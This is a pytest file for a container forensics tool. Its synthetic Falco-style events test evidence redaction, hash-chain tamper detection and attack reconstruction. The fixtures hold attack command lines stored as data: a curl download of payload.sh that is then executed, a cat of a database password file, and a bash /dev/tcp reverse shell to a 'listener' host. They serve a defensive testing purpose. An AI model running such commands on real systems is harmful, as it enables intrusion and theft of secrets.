"""TEST-ONLY synthetic events. They exercise the evidence pipeline, integrity checks and the reconstruction logic.
They are NOT evidence of live Falco capture - that is demonstrated by simulations/run_attack.sh on a Linux host."""
import os
import stat
import uuid
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

from app.main import app
from app.services import containers as svc
from evidence.evidence_manager import get_manager
from evidence.integrity import verify_case, verify_record
from evidence.redaction import redact_env, redact_obj
from reconstruction.engine import reconstruct

H = {"X-Ingest-Token": "test-token"}
client = TestClient(app)


def make_case():
    cid = uuid.uuid4().hex + uuid.uuid4().hex
    meta = {"container_id": cid, "name": "victim", "status": "running", "created_at": "2026-11-18T10:00:00Z",
            "started_at": "2026-11-18T10:00:05Z", "privileged": False, "capabilities": {"add": None, "drop": None},
            "env": ["SYNTHETIC_API_KEY=SYNTHETIC-DEMO-KEY", "LANG=C"],
            "image": {"image_id": "sha256:" + "a" * 64, "name_tag": "lab-victim:latest", "repo_digests": [],
                      "provenance_note": "locally built"}}
    r = svc.upsert_container(meta)
    m = get_manager()
    T = lambda s: f"2026-11-18T10:00:{s:02d}.000000Z"
    m.ingest(cid, "LIFECYCLE", T(0), "docker_api", {"action": "create", "image": "lab-victim:latest"})
    m.ingest(cid, "CONFIG", T(5), "docker_api", {"env": redact_env(meta["env"])})
    m.ingest(cid, "PROCESS", T(12), "falco", {"pid": 100, "ppid": 1, "name": "sh", "exe": "/bin/sh", "cmdline": "sh -c id", "uid": 0})
    m.ingest(cid, "PROCESS", T(18), "falco", {"pid": 101, "ppid": 100, "name": "curl", "exe": "/usr/bin/curl",
                                              "cmdline": "curl -s http://webserver:8080/payload.sh -o /tmp/payload.sh", "uid": 0})
    m.ingest(cid, "FILE", T(19), "falco", {"pid": 101, "proc_name": "curl", "path": "/tmp/payload.sh", "operation": "create"})
    m.ingest(cid, "PROCESS", T(22), "falco", {"pid": 102, "ppid": 1, "name": "sh", "exe": "/bin/sh", "cmdline": "sh /tmp/payload.sh", "uid": 0})
    m.ingest(cid, "FILE", T(23), "falco", {"pid": 102, "proc_name": "sh", "path": "/tmp/.lab_marker", "operation": "create"})
    m.ingest(cid, "PROCESS", T(26), "falco", {"pid": 103, "ppid": 1, "name": "cat", "exe": "/bin/cat", "cmdline": "cat /srv/secrets/db_password.txt", "uid": 0})
    m.ingest(cid, "PROCESS", T(28), "falco", {"pid": 104, "ppid": 1, "name": "bash", "exe": "/bin/bash",
                                              "cmdline": "bash -c exec 3<>/dev/tcp/listener/4444", "uid": 0})
    m.ingest(cid, "NETWORK", T(29), "falco", {"pid": 104, "proc_name": "bash", "direction": "outbound", "proto": "tcp",
                                              "src_ip": "172.20.0.3", "src_port": 40000, "dst_ip": "172.20.0.5", "dst_port": 4444})
    m.ingest(cid, "FILE_CONTENT", T(24), "artifact_collector", {"path": "/tmp/payload.sh", "size": 10, "file_sha256": "b" * 64},
             attachment=b"echo hello\n")
    return r["case_id"], cid


def test_redaction():
    assert redact_env(["SYNTHETIC_API_KEY=abc", "LANG=C"]) == {"SYNTHETIC_API_KEY": "[REDACTED]", "LANG": "C"}
    out = redact_obj({"cmdline": "curl -H 'Authorization: Bearer abc.def' http://x --password=hunter2"})
    assert "abc.def" not in out["cmdline"] and "hunter2" not in out["cmdline"]


def test_verify_pass_and_chain():
    case_id, _ = make_case()
    res = verify_case(case_id)
    assert res["result"] == "PASS", res["problems"]
    assert res["counts"]["VERIFIED"] == 11 and res["chain_ok"] and res["head_ok"]


def test_tamper_detected():
    case_id, cid = make_case()
    recs = verify_case(case_id)["records"]
    target = next(r for r in recs if r["artifact_type"] == "PROCESS")
    root = Path(os.environ["EVIDENCE_DIR"]) / case_id / cid / "process" / f"{target['evidence_id']}.json"
    os.chmod(root, stat.S_IWUSR | stat.S_IRUSR)
    root.write_text(root.read_text().replace("sh -c id", "sh -c XX"))
    res = verify_case(case_id)
    assert res["result"] == "FAIL"
    bad = [r for r in res["records"] if r["status"] == "TAMPERED"]
    assert len(bad) == 1 and bad[0]["evidence_id"] == target["evidence_id"]
    assert verify_record(target["evidence_id"])["status"] == "TAMPERED"


def test_missing_and_manifest_tamper():
    case_id, cid = make_case()
    recs = verify_case(case_id)["records"]
    t = next(r for r in recs if r["artifact_type"] == "NETWORK")
    os.remove(Path(os.environ["EVIDENCE_DIR"]) / case_id / cid / "network" / f"{t['evidence_id']}.json")
    res = verify_case(case_id)
    assert res["counts"]["MISSING"] == 1 and res["result"] == "FAIL"
    # alter a manifest entry -> chain break detected
    mf = Path(os.environ["EVIDENCE_DIR"]) / case_id / "_manifest" / f"{3:010d}.json"
    os.chmod(mf, 0o644)
    mf.write_text(mf.read_text().replace('"sha256":"', '"sha256":"0'))
    res2 = verify_case(case_id)
    assert res2["result"] == "FAIL" and not res2["chain_ok"]


def test_reconstruction_after_deletion():
    case_id, cid = make_case()
    # container deleted: only metadata update + lifecycle evidence - no Docker involved anywhere
    svc.upsert_container({"container_id": cid, "status": "deleted", "deleted_at": "2026-11-18T10:00:45Z"})
    get_manager().ingest(cid, "LIFECYCLE", "2026-11-18T10:00:45Z", "docker_api", {"action": "destroy"})
    r = reconstruct(case_id, persist=True)
    assert r["container_deleted"] and "no Docker access" in r["data_source"]
    titles = [f["title"] for f in r["findings"]]
    assert any("Download tool" in t for t in titles)
    assert any("Downloaded file executed" in t for t in titles)
    assert any("Reverse-shell-style" in t for t in titles)
    assert any("Sensitive path" in t for t in titles)
    kinds = {f["title"]: f["kind"] for f in r["findings"]}
    assert kinds["Reverse-shell-style connection pattern"] == "INFERRED"
    times = [t["time"] for t in r["timeline"]]
    assert times == sorted(times)
    assert {n["type"] for n in r["lineage"]["nodes"]} >= {"registry", "image", "container", "process", "network", "attack"}
    assert not any("destroy" in m["description"] for m in r["missing_evidence"])
    assert r["stats"]["integrity_failures"] == 0


def test_api_end_to_end_and_pdf():
    case_id, cid = make_case()
    assert client.post("/internal/ingest", headers={"X-Ingest-Token": "bad"}, json={}).status_code in (401, 422)
    r = client.post("/internal/ingest", headers=H, json={"container_id": cid[:12], "artifact_type": "PROCESS",
                    "event_time": 1792317630123456789, "source": "falco",
                    "payload": {"pid": 9, "ppid": 1, "name": "whoami", "cmdline": "whoami"}})
    assert r.status_code == 200, r.text
    assert client.get("/api/overview").json()["evidence_total"] >= 11
    assert client.get(f"/api/lookup?q={cid[:10]}").json()["case_id"] == case_id
    assert len(client.get(f"/api/cases/{case_id}/timeline").json()["timeline"]) == 12
    assert client.post(f"/api/cases/{case_id}/verify").json()["result"] == "PASS"
    pdf = client.get(f"/api/cases/{case_id}/report.pdf")
    assert pdf.status_code == 200 and pdf.content.startswith(b"%PDF")
    assert client.get("/api/containers").json()
